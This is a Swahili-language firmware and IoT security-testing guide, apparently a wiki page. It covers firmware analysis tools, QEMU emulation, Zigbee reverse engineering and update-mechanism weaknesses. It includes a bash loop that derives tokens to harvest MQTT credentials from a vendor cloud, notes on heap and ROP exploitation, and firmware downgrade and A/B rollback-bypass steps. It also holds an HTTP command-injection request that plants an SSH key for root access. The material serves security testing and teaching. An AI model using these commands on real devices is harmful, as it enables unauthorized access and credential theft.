- Jozi zilizopachikwa kwa uchanganuzi zaidi
- Seva za wavuti na faili jozi za kawaida za vifaa vya IoT

Zana kadhaa husaidia kufichua taarifa nyeti na udhaifu ndani ya mfumo wa faili:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) na [**Firmwalker**](https://github.com/craigz28/firmwalker) kwa ajili ya kutafuta taarifa nyeti
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) kwa ajili ya uchanganuzi wa kina wa programu dhibiti
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), na [**EMBA**](https://github.com/e-m-b-a/emba) kwa ajili ya uchanganuzi tuli na unaobadilika

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Ukaguzi wa Usalama wa Faili Jozi Zilizokusanywa

Msimbo chanzo na faili jozi zilizokusanywa zinazopatikana kwenye mfumo wa faili lazima zichunguzwe ili kubaini udhaifu. Zana kama **checksec.sh** za faili jozi za Unix na **PESecurity** za faili jozi za Windows husaidia kutambua faili jozi zisizo na ulinzi zinazoweza kutumiwa vibaya.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Kukusanya usanidi wa wingu na vitambulisho vya MQTT kupitia tokeni za URL zinazotokana na kifaa

Vituo vingi vya IoT hupata usanidi wa kila kifaa kutoka kwa kituo cha wingu chenye URL inayofanana na hii:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Wakati wa kuchanganua programu dhibiti, unaweza kugundua kwamba `<token>` inatokana ndani ya kifaa kwa kutumia kitambulisho cha kifaa na siri iliyowekwa kwenye msimbo, kwa mfano:

- token = MD5( deviceId || STATIC_KEY ) na huwakilishwa kama heksadesimali ya herufi kubwa

Muundo huu humwezesha yeyote anayejua deviceId na STATIC_KEY kutengeneza upya URL na kupata usanidi wa wingu, ambao mara nyingi hufichua vitambulisho vya MQTT vilivyo katika maandishi wazi na viambishi awali vya mada.

Mtiririko wa kazi wa vitendo:

1) Toa deviceId kutoka kwenye kumbukumbu za kuwasha kupitia UART

- Unganisha adapta ya UART ya 3.3V (TX/RX/GND) na unasa kumbukumbu:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Tafuta mistari inayoonyesha muundo wa URL ya usanidi wa wingu na anwani ya broker, kwa mfano:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Rejesha STATIC_KEY na algoriti ya tokeni kutoka kwenye programu dhibiti

- Pakia faili jozi kwenye Ghidra/radare2 na utafute njia ya usanidi ("/pf/") au matumizi ya MD5.
- Thibitisha algoriti (k.m., MD5(deviceId||STATIC_KEY)).
- Tengeneza tokeni kwa Bash na ubadilishe thamani ya digest kuwa herufi kubwa:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Kusanya usanidi wa wingu na vitambulisho vya MQTT

- Tunga URL na upakue JSON kwa curl; ichanganue kwa jq ili kutoa siri:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Tumia vibaya MQTT iliyo katika maandishi wazi na ACL dhaifu za mada (ikiwa zipo)

- Tumia vitambulisho vilivyorejeshwa ili kujiandikisha kupokea mada za matengenezo na kutafuta matukio nyeti:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Orodhesha vitambulisho vya vifaa vinavyotabirika (kwa kiwango kikubwa, kwa idhini)

- Mifumo mingi ya ikolojia hujumuisha baiti za OUI ya mtengenezaji/bidhaa/aina, zikifuatiwa na kiambishi tamati cha mfuatano.
- Unaweza kupitia vitambulisho vinavyowezekana, kupata tokeni na kuchukua usanidi kwa programu:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Vidokezo
- Pata idhini ya wazi kila wakati kabla ya kujaribu kuorodhesha kwa wingi.
- Inapowezekana, pendelea uigaji au uchanganuzi tuli ili kurejesha siri bila kurekebisha maunzi lengwa.


Mchakato wa kuiga programu dhibiti huwezesha **uchanganuzi unaobadilika** wa uendeshaji wa kifaa au wa programu mahususi. Mbinu hii inaweza kukabili changamoto zinazohusiana na utegemezi wa maunzi au usanifu, lakini kuhamisha mfumo wa faili wa msingi au programu-bainari mahususi hadi kwenye kifaa chenye usanifu na mpangilio wa baiti unaolingana, kama vile Raspberry Pi, au hadi kwenye mashine pepe iliyoundwa awali, kunaweza kurahisisha majaribio zaidi.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Kuiga Programu-bainari Binafsi

Kwa kuchunguza programu moja, ni muhimu kutambua mpangilio wa baiti na usanifu wa CPU wa programu hiyo.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Mfano wa Usanifu wa MIPS

Ili kuiga programu-bainari ya usanifu wa MIPS, unaweza kutumia amri:

```bash
file ./squashfs-root/bin/busybox
```

Na ili kusakinisha zana zinazohitajika za uigaji:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Kwa MIPS (mpangilio wa baiti wa big-endian), tumia `qemu-mips`, na kwa programu-bainari za little-endian, chaguo litakuwa `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Uigaji wa Usanifu wa ARM

Kwa programu-bainari za ARM, mchakato ni sawa; kiigaji cha `qemu-arm` hutumika kuziiga.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Uigaji wa Mfumo Mzima

Zana kama vile [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) na nyingine hurahisisha uigaji kamili wa programu dhibiti, huendesha mchakato huo kiotomatiki na kusaidia katika uchanganuzi unaobadilika.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Kuunda upya mifumo ya faili ya msingi iliyogawanywa na kuthibitishwa kwa ajili ya uigaji

Ikiwa superblock ya SquashFS inasomeka lakini nafasi za inode, saraka au jedwali la vipande haziwezekani, usibadilishe `unsquashfs` mara moja. Changanua kinyume programu-bainari ya kuwasha ya awali na uunde upya grafu ya kifaa cha vizuizi inayoanzisha: mifumo iliyopachikwa inaweza kuonyesha kizigeu cha msingi kinachoonekana kuwa cha kawaida, lakini ikaunda mfumo halisi wa faili kwa ramani ya `dm-linear` inayoongeza sekta zilizokopwa kutoka kizigeu kingine. Ukaguzi wa superblock pekee unaweza kufaulu hata kama kila kizuizi cha metadata kinachofuata kimehamishwa.<sup>[[11]](#references)</sup>

Hifadhi hesabu za firmware kama zilivyo hasa. Hasa, bainisha kama urefu ni kwa baiti, sekta za baiti 512, au kurasa za KiB 4; rudia mabadiliko ya biti na ukataji kwa mpangilio wake wa awali; na zingatia maeneo ya mwisho yanayotegemea benki katika miundo ya A/B. Kwa mfano, `(partition_bytes >> 12) << 3` kwanza hukata hadi kwenye mpaka wa KiB 4, kisha tu huonyesha matokeo kwa sekta za baiti 512; kuibadilisha na `partition_bytes // 512` kunaweza kusogeza eneo lililoongezwa kwa kilobaiti chache na kuharibu majedwali yote ya SquashFS yanayofuata.<sup>[[11]](#references)</sup>

Utaratibu muhimu wa uthibitishaji ni:<sup>[[11]](#references)</sup>

1. Rejesha kifaa chanzo, sekta ya mwanzo, na urefu wa kila sehemu ya `dm-linear` kutoka kwenye mfumo-bainishi/jozi ya init.
2. Unganisha au panga maeneo hayo bila kubadilisha kanuni za upatanishaji wake.
3. Ikiwa utoaji bado unashindikana, tafuta ndani ya eneo dogo tu linalozunguka mpaka uliokadiriwa na uhakikishe kuna miundo kadhaa halali ya metadata mfululizo, badala ya kukubali superblock inayoonekana kuwa sahihi pekee.
4. Endesha `unsquashfs` ambayo haijabadilishwa kwenye picha iliyoundwa upya; kupita kwa mafanikio kwenye saraka na vipande vyote ni ushahidi thabiti zaidi kuliko `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Ubadilishaji wa dm-verity unaodhibitiwa na mchambuzi

Mchambuzi anapodhibiti kernel ya QEMU, initramfs na diski pepe, mfumo wa mizizi uliorekebishwa unaweza kuwashwa kwa kubadilisha PID 1 ya uthibitishaji ya mtengenezaji na init ndogo iliyounganishwa tuli. Huu ni **ubadilishaji wa mnyororo wa kuwasha katika maabara**, si kuvunja dm-verity, sahihi yake ya RSA, Secure Boot, au ufunguo uliofungwa kwa TPM.<sup>[[11]](#references)</sup>

Init mbadala inapaswa kuiga sehemu za kiutendaji za njia ya awali ya kuwasha: weka `devtmpfs`, ita `setsid()`, unganisha `/dev/console` na vifafanuzi vya faili 0–2, weka `/proc` na `/sys`, subiri kifaa cha bloku kilichotolewa, weka mfumo wa mizizi uliohaririwa katika hali ya kusoma pekee, tenganisha mifumo-ghushi ya faili ya mfumo wa mizizi wa awali, hamishia kipachiko kipya kwenye `/`, `chroot`, na utekeleze `execve()` ya `/sbin/init` ya awali ya firmware. Kutenganisha `/dev`, `/proc`, na `/sys` **kabla** ya `MS_MOVE` huzuia kutenganisha kimakosa sehemu za kupachika za mfumo mpya wa mizizi.<sup>[[11]](#references)</sup>

Weka hali ya kifaa inayoweza kubadilika tofauti na mfumo wa mizizi uliorekebishwa usiobadilika. Uwekeleo wa qcow2 unaweza kuhifadhi hali ya LVM ya diski ya awali huku diski ya pili ya virtio ya kusoma pekee ikitoa SquashFS iliyohaririwa:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Utatuzi wa hitilafu za hali ya picha nje ya mtandao

Kagua hali endelevu nje ya mashine-mgeni wakati kuwasha polepole, hati za uanzishaji zinazoharibu data, au kumbukumbu za dashibodi zisizotegemeka zinaficha hitilafu. Usiambatishe kamwe uwekeleo unaotumiwa na VM inayoendesha; ufichue kwa kutumia `qemu-nbd`, zuia ugunduzi wa LVM kwenye kizigeu cha NBD kilichokusudiwa, na zima kundi la ujazo kabla ya kukitenganisha.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Kwa utenganishaji wa hitilafu unaoweza kurudiwa, andika faili za alama zenye mihuri ya muda kwenye ujazo thabiti unaoweza kuandikwa na uzithibitishe nje ya mtandao; `/dev/kmsg`, FIFO, na dashibodi za muda zinaweza kutoa matokeo hasi ya uongo kutokana na udhibiti wa kasi au kusitishwa mapema kwa mchakato. Pia linganisha violesura halisi katika tabaka mbalimbali kabla ya kubadilisha msimbo usiohusika: `uname -r` dhidi ya `/lib/modules/`, vipengele vya ext4 vilivyo kwenye diski dhidi ya usanidi wa kernel, na kizazi cha Mesa `libGL` dhidi ya ABI ya kiendeshi cha DRI na majina ya viendeshi yanayotokana na PCI. Kipengele kinaweza kuwepo na hata `dlopen()` ikafaulu, lakini bado kisitumike kwa sababu mtumiaji wake anatarajia ABI tofauti.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Uchambuzi wa Kihali kwa Vitendo

Katika hatua hii, mazingira ya kifaa halisi au yaliyoigwa hutumiwa kwa uchambuzi. Ni muhimu kudumisha ufikiaji wa ganda kwa OS na mfumo wa faili. Uigaji huenda usiige kikamilifu mwingiliano wa maunzi, hivyo wakati mwingine ni lazima uanzishe upya uigaji. Uchambuzi unapaswa kuchunguza tena mfumo wa faili, kutumia kurasa za wavuti zilizo wazi na huduma za mtandao, na kuchunguza udhaifu wa kipakiaji cha mfumo. Majaribio ya uadilifu wa programu dhibiti ni muhimu ili kutambua udhaifu unaoweza kusababishwa na milango ya nyuma.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Mbinu za Uchambuzi wa Wakati wa Uendeshaji

Uchambuzi wa wakati wa uendeshaji huhusisha kuingiliana na mchakato au mfumo jozi katika mazingira yake ya uendeshaji, kwa kutumia zana kama gdb-multiarch, Frida na Ghidra kuweka sehemu za kusimamisha utekelezaji na kutambua udhaifu kupitia fuzzing na mbinu nyingine.

Kwa vifaa lengwa vilivyopachikwa ambavyo havina kitatuzi kamili, **nakili `gdbserver` iliyounganishwa kwa tuli** kwenye kifaa na uunganishe kwa mbali:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Uchoraji wa ramani ya ujumbe wa Zigbee / kichakataji-shirikishi cha redio

Kwenye vitovu vya IoT, mrundikano wa RF mara nyingi hugawanywa kati ya **MCU ya redio** na mchakato wa userland wa Linux. Mtiririko muhimu wa kazi ni kuchora ramani ya njia:<sup>[[8]](#references)</sup>

1. **Fremu ya RF** hewani
2. **Kichanganuzi cha upande wa kidhibiti** kwenye MCU ya redio
3. **Itifaki ya maandishi ya serial/UART au TLV** inayotumwa kwa Linux (kwa mfano `/dev/tty*`)
4. **Kisambazaji cha programu** katika daemon kuu
5. **Kishughulikiaji mahususi cha itifaki / mashine ya hali**

Muundo huu huunda maeneo mawili ya uchunguzi wa uhandisi-rejeshi badala ya moja. Ikiwa kidhibiti hubadilisha fremu za redio za mfumo jozi kuwa itifaki ya maandishi kama `Group,Command,arg1,arg2,...`, bainisha:

- **Vikundi vya ujumbe** na jedwali za usambazaji
- Ni ujumbe upi unaweza kutoka kwenye **mtandao** na upi unatoka kwa kidhibiti chenyewe
- Sehemu halisi za **utambulisho mahususi wa mtengenezaji** (kwa mfano `manufacturer_code` ya Zigbee na `cluster_command` maalum)
- Ni vishughulikiaji vipi vinavyoweza kufikiwa tu wakati wa **usajili kwenye mtandao**, ugunduzi, au hatua za kupakua programu dhibiti/mfano

Kwa Zigbee hasa, nasa trafiki ya kuoanisha na uangalie ikiwa kifaa lengwa bado kinatumia **Ufunguo wa Kiungo** chaguomsingi `ZigBeeAlliance09`. Ikiwa ndivyo, kunasa trafiki ya usajili kunaweza kufichua **Ufunguo wa Mtandao**. Misimbo ya usakinishaji ya Zigbee 3.0 hupunguza hatari hii, kwa hiyo kumbuka ikiwa kifaa kilichojaribiwa kweli inailazimisha itumike.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Vishughulikiaji vya itifaki mahususi vya mtengenezaji na ufikikaji unaodhibitiwa na FSM

Amri za Zigbee/ZCL mahususi za mtengenezaji mara nyingi huwa shabaha bora kuliko makundi yaliyosanifishwa kwa sababu hupitisha data kwenye **msimbo maalum wa uchanganuzi** na **FSM** za ndani ambazo hazijathibitishwa kwa kina kama zilivyo nyingine.<sup>[[8]](#references)</sup>

Mtiririko wa kazi wa vitendo:

- Chunguza kisambazaji cha amri kwa uhandisi-rejeshi hadi upate **kishughulikiaji kinachotumiwa na mtengenezaji pekee**.
- Bainisha majedwali ya **hali ya FSM**, **tukio**, **ukaguzi**, **kitendo** na **hali inayofuata** .
- Tambua **hali za mpito** zinazoendelea kiotomatiki na matawi ya kujaribu tena/kosa ambayo hatimaye huweka upya au kuachilia hali inayodhibitiwa na mshambuliaji.
- Thibitisha ni ubadilishanaji upi halali wa itifaki unaohitajika ili kuweka daemon katika hali iliyo hatarini, badala ya kudhani kuwa kishughulikiaji chenye hitilafu kinaweza kufikiwa kila wakati.

Kwa itifaki zinazotegemea muda, kucheza tena pakiti kutoka kwenye mfumo wa Python kunaweza kuwa polepole mno. Mbinu ya kuaminika zaidi ni kuiga kifaa halali kwenye maunzi halisi (kwa mfano **nRF52840**) kwa kutumia stack ya kiwango cha mtengenezaji ili uweze kufichua **vituo vya mwisho**, **sifa**, na muda wa kuanzisha kifaa unaofaa.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Aina ya hitilafu ya vipakuliwa vilivyogawanywa katika daemon zilizopachikwa

Aina ya hitilafu inayojirudia katika programu dhibiti hutokea kwenye **vipakuliwa vilivyogawanywa vya blob/modeli/usanidi**:<sup>[[8]](#references)</sup>

1. **Kipande cha kwanza** (`offset == 0`) huhifadhi `ctx->total_size` na kutenga `malloc(total_size)`.
2. Vipande vinavyofuata hukagua tu sehemu za **ndani ya pakiti** zinazodhibitiwa na mshambuliaji, kama vile `packet_total_size >= offset + chunk_len`.
3. Nakala hutumia `memcpy(&ctx->buffer[offset], chunk, chunk_len)` bila kuikagua dhidi ya **ukubwa wa awali uliotengewa**.

Hii humwezesha mshambuliaji kutuma:

- Kipande cha kwanza halali chenye jumla ya ukubwa iliyotangazwa iliyo **ndogo** ili kulazimisha utengaji mdogo wa kumbukumbu ya heap.
- Kipande cha baadaye chenye **offset inayotarajiwa** lakini chenye `chunk_len` kubwa zaidi.
- Ukubwa ghushi wa ndani ya pakiti unaopita ukaguzi mpya huku bado ukisababisha kufurika kwa bafa iliyotengewa awali.

Wakati njia iliyo hatarini iko nyuma ya mantiki ya kuanzisha kifaa, unyonyaji lazima ujumuishe **uigaji wa kifaa** wa kutosha ili kuiweka lengwa katika hali inayotarajiwa ya upakuaji wa modeli au blob kabla ya kutuma vipande vilivyoharibika.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Vichochezi vya `free()` vinavyoendeshwa na itifaki

Katika daemon zilizopachikwa, njia rahisi zaidi ya kuchochea unyonyaji wa metadata ya heap mara nyingi si "kusubiri usafishaji" bali ni **kulazimisha ushughulikiaji wa makosa wa itifaki yenyewe**:<sup>[[8]](#references)</sup>

- Tuma vipande vya ufuatiliaji vilivyoharibika ili kuisukuma FSM kwenye hali ya **kujaribu tena** au **hitilafu** .
- Vuka kiwango cha juu cha majaribio tena ili daemon **iweke upya muktadha** na kuachilia bafa iliyoharibika.
- Tumia `free()` hii inayotabirika ili kuchochea kanuni za allocator kabla mchakato haujaanguka kwa sababu nyingine zisizohusiana.

Hili ni muhimu hasa dhidi ya allocator za **aina ya musl/uClibc/dlmalloc** katika Linux iliyopachikwa, ambako kuharibu metadata ya chunk kunaweza kubadilisha mantiki ya unlink/unbin kuwa primitive ya uandishi. Muundo thabiti ni kuharibu **sehemu ya ukubwa** ili kuelekeza upitishaji wa allocator kwenye **chunks ghushi zilizowekwa ndani ya bafa iliyofurika**, badala ya kufuta mara moja viashiria halisi vya bin na kusababisha mchakato kuanguka.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Unyonyaji wa Bainari na Uthibitisho wa Dhana

Kutengeneza PoC ya udhaifu uliotambuliwa kunahitaji uelewa wa kina wa usanifu lengwa na upangaji programu kwa lugha za kiwango cha chini. Kinga za wakati wa utekelezaji wa bainari hazipatikani mara nyingi katika mifumo iliyopachikwa, lakini zinapokuwepo, mbinu kama vile Return Oriented Programming (ROP) zinaweza kuhitajika.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Maelezo ya unyonyaji wa fastbin ya uClibc (Linux iliyopachikwa)

- **Fastbin + uunganishaji:** uClibc hutumia fastbin zinazofanana na za glibc. Utengaji mkubwa wa baadaye unaweza kuchochea `__malloc_consolidate()`, kwa hiyo chunk yoyote ghushi lazima ipite ukaguzi (ukubwa unaokubalika, `fd = 0`, na chunks zinazoizunguka kuonekana kuwa "zinatumika").<sup>[[6]](#references)</sup>
- **Faili za binary zisizo za PIE chini ya ASLR:** ikiwa ASLR imewezeshwa lakini faili kuu ya binary ni **isiyo ya PIE**, anwani za `.data/.bss` ndani ya binary huwa thabiti. Unaweza kulenga eneo ambalo tayari linafanana na kichwa halali cha kipande cha heap ili kuelekeza ugawaji wa fastbin kwenye **jedwali la viashiria vya vitendaji**.
- **NUL inayosimamisha kichanganuzi:** JSON inapochanganuliwa, `\x00` ndani ya mzigo wa data inaweza kusimamisha uchanganuzi huku ikihifadhi baiti zinazofuata zinazodhibitiwa na mshambuliaji kwa ajili ya stack pivot/ROP chain.
- **Shellcode kupitia `/proc/self/mem`:** ROP chain inayopiga simu kwa `open("/proc/self/mem")`, `lseek()`, na `write()` inaweza kuweka shellcode inayoweza kutekelezwa kwenye ramani ya kumbukumbu inayojulikana na kuruka hadi hapo.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Mifumo ya Uendeshaji Iliyotayarishwa kwa Uchambuzi wa Firmware

Mifumo ya uendeshaji kama [AttifyOS](https://github.com/adi0x90/attifyos) na [EmbedOS](https://github.com/scriptingxss/EmbedOS) hutoa mazingira yaliyosanidiwa mapema kwa ajili ya majaribio ya usalama wa firmware, yakiwa na zana zinazohitajika.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Mifumo ya Uendeshaji Iliyotayarishwa kwa Kuchanganua Firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS ni distro iliyoundwa kukusaidia kufanya tathmini ya usalama na majaribio ya kupenya kwa vifaa vya Intaneti ya Vitu (IoT). Inakuokoa muda mwingi kwa kutoa mazingira yaliyosanidiwa mapema yenye zana zote zinazohitajika.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): Mfumo wa uendeshaji wa majaribio ya usalama wa mifumo iliyopachikwa, unaotegemea Ubuntu 18.04 na uliosakinishiwa mapema zana za majaribio ya usalama wa firmware.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Mashambulizi ya Kushusha Toleo la Firmware na Mbinu za Usasishaji Zisizo Salama

Hata wakati mtengenezaji anapotekeleza ukaguzi wa saini za kriptografia kwa picha za firmware, **ulinzi dhidi ya kurejesha toleo la zamani (kulishusha) mara nyingi haujumuishwi**. Wakati kipakiaji cha boot au cha urejeshaji kinapothibitisha saini tu kwa kutumia ufunguo wa umma uliopachikwa lakini hakilinganishi *toleo* (au kaunta inayoongezeka kwa hatua moja tu) la picha inayowekwa, mshambuliaji anaweza kusakinisha kihalali **firmware ya zamani iliyo hatarini ambayo bado ina saini halali** na hivyo kurudisha udhaifu uliokuwa umerekebishwa.<sup>[[4]](#references)</sup>

Mtiririko wa kawaida wa shambulizi:

1. **Pata picha ya zamani iliyotiwa saini**
   * Ipakue kutoka kwenye tovuti ya umma ya mtengenezaji, CDN au tovuti ya usaidizi.
   * Itolee kutoka kwenye programu saidizi za simu/kompyuta ya mezani (kwa mfano, ndani ya Android APK chini ya `assets/firmware/`).
   * Ipate kutoka kwenye hazina za wahusika wengine kama vile VirusTotal, nyaraka za Intaneti, vikao, n.k.
2. **Pakia au toa picha hiyo kwa kifaa** kupitia njia yoyote ya usasishaji iliyo wazi:
   * Kiolesura cha wavuti, API ya programu ya simu, USB, TFTP, MQTT, n.k.
   * Vifaa vingi vya IoT vya watumiaji vina miisho ya HTTP(S) *isiyohitaji uthibitishaji* inayokubali blobu za firmware zilizosimbwa kwa Base64, kuzifafanua upande wa seva na kuanzisha urejeshaji/usasishaji.
3. Baada ya kushusha toleo, tumia udhaifu uliorekebishwa katika toleo jipya zaidi (kwa mfano, kichujio cha kuzuia uingizaji wa amri kilichoongezwa baadaye).
4. Kwa hiari, rejesha picha ya hivi karibuni au zima masasisho ili kuepuka kugunduliwa baada ya kupata udumifu.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Mfano: Uingizaji wa Amri Baada ya Kushusha Toleo

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

Katika firmware iliyo hatarini (iliyoshushwa toleo), kigezo cha `md5` huunganishwa moja kwa moja kwenye amri ya shell bila kusafishwa, na hivyo kuruhusu uingizaji wa amri zozote (hapa – kuwezesha ufikiaji wa root kwa kutumia ufunguo wa SSH). Matoleo ya baadaye ya programu dhibiti yalianzisha kichujio cha msingi cha herufi, lakini kwa kuwa hakuna ulinzi dhidi ya kushusha toleo, marekebisho hayo hayana maana.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Kutoa Programu Dhibiti Kutoka kwa Programu za Simu

Wachuuzi wengi hujumuisha picha kamili za programu dhibiti ndani ya programu zao saidizi za simu ili programu iweze kusasisha kifaa kupitia Bluetooth/Wi-Fi. Vifurushi hivi kwa kawaida huhifadhiwa bila usimbaji fiche ndani ya APK/APEX katika njia kama `assets/fw/` au `res/raw/`. Zana kama `apktool`, `ghidra`, au hata `unzip` ya kawaida hukuwezesha kutoa picha zilizotiwa saini bila kugusa kifaa halisi.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Kukwepa ulinzi dhidi ya kurudisha nyuma toleo kwa kutumia kisasishaji pekee katika miundo ya nafasi A/B

Baadhi ya wachuuzi hutekeleza kweli **kizuizi cha hatua kwa hatua** dhidi ya kushusha toleo, lakini ndani ya mantiki ya *kisasishaji* pekee (kwa mfano, utaratibu wa UDS kupitia CAN, amri ya urejeshaji, au wakala wa OTA wa nafasi ya mtumiaji). Ikiwa baadaye **kipakiaji cha kuwasha** hukagua tu saini/CRC ya picha na kuamini jedwali la sehemu au metadata ya nafasi, ulinzi dhidi ya kurudisha nyuma toleo bado unaweza kukwepwa.<sup>[[7]](#references)</sup>

Muundo dhaifu wa kawaida:

- Metadata ya programu dhibiti ina maelezo ya toleo na **kizuizi cha usalama kinachoongezeka kwa hatua** / kaunta inayoongezeka tu.
- Kisasishaji hulinganisha kizuizi cha picha na thamani iliyohifadhiwa kwenye hifadhi endelevu na kukataa picha za zamani zilizotiwa saini.
- Kipakiaji cha kuwasha **hakichanganui** kizuizi hicho, na hukagua tu kichwa, CRC na saini kabla ya kuwasha nafasi iliyochaguliwa.
- Uamilishaji wa nafasi huhifadhiwa kando katika jedwali la sehemu au kaunta ya kizazi ya kila nafasi, na **haujaunganishwa kwa njia ya kriptografia** na muhtasari sahihi wa programu dhibiti iliyothibitishwa.

Hili huunda mbinu ya **kuthibitisha picha moja / kuwasha picha nyingine** katika mifumo yenye nafasi mbili. Mshambuliaji akifaulu kufanya kisasishaji kiweke nafasi B kuwa lengwa la kuwasha linalofuata kwa kutumia picha ya sasa iliyotiwa saini, na baadaye akaweza kubadilisha yaliyomo kwenye nafasi B kabla ya kuwasha upya, kipakiaji cha kuwasha bado kinaweza kuwasha picha iliyoshushwa toleo kwa sababu huamini tu metadata ya nafasi ambayo tayari imehifadhiwa.

Muundo wa kawaida wa matumizi mabaya:

1. Pakia programu dhibiti **ya sasa iliyotiwa saini** kwenye nafasi tulivu na uendeshe utaratibu wa kawaida wa uthibitishaji/ubadilishaji ili mpangilio uweke nafasi hiyo kuwa inayofuata kuwashwa.
2. **Usiwake upya bado**. Anzisha tena utaratibu wa kuandaa/kufuta nafasi katika kipindi hicho hicho.
3. Tumia vibaya hali ya kuwasha iliyopitwa na wakati au mantiki ya uteuzi wa nafasi iliyopitwa na wakati ili kisasishaji kifute **nafasi ileile halisi** ambayo ilikuwa imechaguliwa kuwashwa hivi punde.
4. Andika programu dhibiti **ya zamani lakini ambayo bado imetiwa saini** kwenye nafasi hiyo.
5. Ruka utaratibu wa uthibitishaji unaotekeleza kizuizi hicho na uwashe upya moja kwa moja.
6. Kipakiaji cha kuwasha huchagua nafasi iliyowekwa kuwa hai, hukagua saini/uadilifu pekee, kisha huwasha picha ya zamani.

Mambo ya kuangalia unapochanganua utekelezaji wa masasisho ya A/B:

- Uteuzi wa nafasi unaotokana na **bendera za wakati wa kuwasha** ambazo hazisasishwi upya baada ya ubadilishaji kufanikiwa.
- Ratiba ya aina ya `prepare_passive_slot()` inayofuta nafasi kwa kutegemea hali iliyopitwa na wakati badala ya **mpangilio wa sasa uliothibitishwa**.
- Kazi ya aina ya `part_write_layout()` inayoongeza tu **kaunta ya kizazi** / bendera ya hali amilifu na haihifadhi heshi ya picha iliyothibitishwa.
- Ukaguzi wa kuzuia kurudi nyuma umewekwa kwenye msimbo wa userspace au wa kisakinishi, lakini **sio** kwenye ROM / bootloader / hatua za secure boot.
